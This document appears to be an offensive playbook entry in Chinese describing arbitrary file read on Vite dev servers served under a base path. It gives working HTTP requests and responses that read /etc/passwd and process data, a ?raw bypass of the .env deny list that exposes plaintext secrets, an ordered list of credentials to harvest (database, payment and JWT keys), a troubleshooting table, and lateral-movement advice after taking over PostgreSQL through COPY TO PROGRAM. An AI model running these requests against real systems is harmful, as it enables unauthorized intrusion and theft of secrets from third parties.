# Vite dev server（base=/static/）→ /static/@fs/<绝对路径> 任意文件读取

## 一、前置条件
1. 目标在跑 Vite **dev** server（`node .../vite --host`），HTTP 可直达（本例仅 Docker 内网可达，从同网络已攻陷容器发起）。
2. 站点配置了 `base`（本例 `/static/`）。**`@fs` 必须拼在 base 之后**，直接打 `/@fs/...` 会 404。
3. `server.fs.allow` 未收窄：默认应限制为 workspace root，本例放行了整个文件系统（`server.fs.strict: false` 或 allow 含 `/`），因此可越出项目根读 `/etc/passwd`。
4. Host 头不是被 `server.allowedHosts` 拒绝的域名（用 `localhost`、`127.0.0.1` 或直连 IP）。

## 二、请求原文（实测，逐条 200）

### 1) 读容器任意文件 —— 判定越出项目根
```
GET /static/@fs/etc/passwd HTTP/1.1
Host: localhost
Connection: close
```
```
HTTP/1.1 200 OK

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

### 2) 确认进程身份与工作目录
```
GET /static/@fs/proc/self/cmdline HTTP/1.1
Host: localhost
Connection: close
```
```
HTTP/1.1 200 OK

node /code/node_modules/.bin/vite --host
```
→ 确认是 Vite dev server，CWD `/code`，`.env` / 源码路径为 `/code/...`。

### 3) 双斜杠变体 —— 说明只做 base 字符串拼接
```
GET /static/@fs//etc/passwd HTTP/1.1
Host: localhost
Connection: close
```
→ `HTTP/1.1 200 OK`

## 三、判据
- `200` + `/etc/passwd` 正文 ⇒ 任意绝对路径读取成立（high）。
- `200` + `node .../vite` ⇒ 目标确为 dev server，可继续读源码与 `.env`。
- `404` ⇒ 不是 Vite，或 base 猜错（见第五节）。
- `403` ⇒ 优先怀疑 allowedHosts（Host 头），其次 fs.allow / fs.deny（见第五节）。

## 四、拿到读取后的取数顺序
```
/proc/self/cmdline            # 取 CWD 与启动参数（--host / --port / 自定义 config）
$CWD/.env  $CWD/.env.local    # 数据库、支付/代付密钥、JWT 密钥 —— 必须加 ?raw
$CWD/package.json             # 依赖与脚本，确认框架与版本
$CWD/vite.config.*            # base、proxy 规则（常暴露后端与内部服务地址）
$CWD/src/**                   # 资金接口、签名算法、限额与风控阈值（配合 ?raw 取原始 TS）
/proc/1/environ /proc/self/environ   # 进程环境变量（NUL 分隔，cat -v 或 tr '\0' '\n' 落地后看）
```

**关于 `.env`（2026-11-08 纠偏）**：Vite 默认 `server.fs.deny` 含 `.env`/`.env.*`/`*.pem`/`*.crt`/`**/.git/**`，
直接请求 `/static/@fs/code/.env` 返回 **403**；但加查询串 **`?raw`** 即可绕过
（`GET /static/@fs/code/.env?raw` → 200、`Content-Type: text/javascript`、
正文 `export default "# Django Configuration\nSECRET_KEY=..."`）。
因此 `.env` 是**可读的**，且拿到的是整份明文密钥 —— 详见条目
`vite-public-devserver-fs-raw-env-credential-leak`（id 966，公网入口 + 全栈凭据泄露）。

## 五、失败原因对照表
| 现象 | 原因 | 处置 |
|---|---|---|
| `/@fs/etc/passwd` → 404 | 站点配了 base | 试 `/<base>/@fs/`：从 `GET /` 的 HTML 里找 `<script src="/xxx/@vite/client">` 或 `/xxx/src/main.ts`；常见 base 为 `/static/`、`/app/`、`/vite/` |
| 真实域名访问一律 403，直连 IP 正常 | `server.allowedHosts` 白名单 | 加 `Host: localhost` 或直连 IP；别再拿业务域名当 Host |
| 项目内文件 200，`/etc/passwd` → 403 | `fs.allow` 限定 workspace root | 退回源码读取路线：`/@fs/<项目根>/src/**`、`.ts/.astro/.py` 加 `?raw` 取原始源码 |
| `.env` → 403、源码 200 | `fs.deny` 默认名单 | **加 `?raw`**（实测有效，见第四节纠偏）；`%2e`、`%00`、`?import` 无效果，别浪费时间 |
| 目录本身 200 但文件 404 | 路径拼错（少了 CWD 前缀） | 用 `/proc/self/cmdline` 或页面 `data-vite-dev-id` 校准绝对路径 |

## 六、与本条并存的另一形态
同族但判据相反的是「裸 `/@fs/` + `fs.allow` 限定项目根」：`/@fs/etc/passwd` 403，只能读项目源码（条目 `vite-dev-server-暴露-astro-生产误跑-dev-fs-raw-读取项目源码`）。两种务必分清：**先探 `/etc/passwd`，200 走本条，403 走源码路线。**

## 七、来源语境（可复用的横向思路）
目标为多容器应用栈：外层先拿下 PostgreSQL（5432 超级用户 + `COPY TO PROGRAM` 取得容器命令执行），再由该 DB 容器访问同 Docker 网络的 Vite 容器 5173 端口完成读取。同一 `/24` 还有 db/redis/rabbitmq/web/websocket/celery_worker/celery_beat/kafka_consumer 等容器，从 DB 容器全部可达 —— 说明"打穿一个容器后按服务发现横扫同网段"是高收益动作。
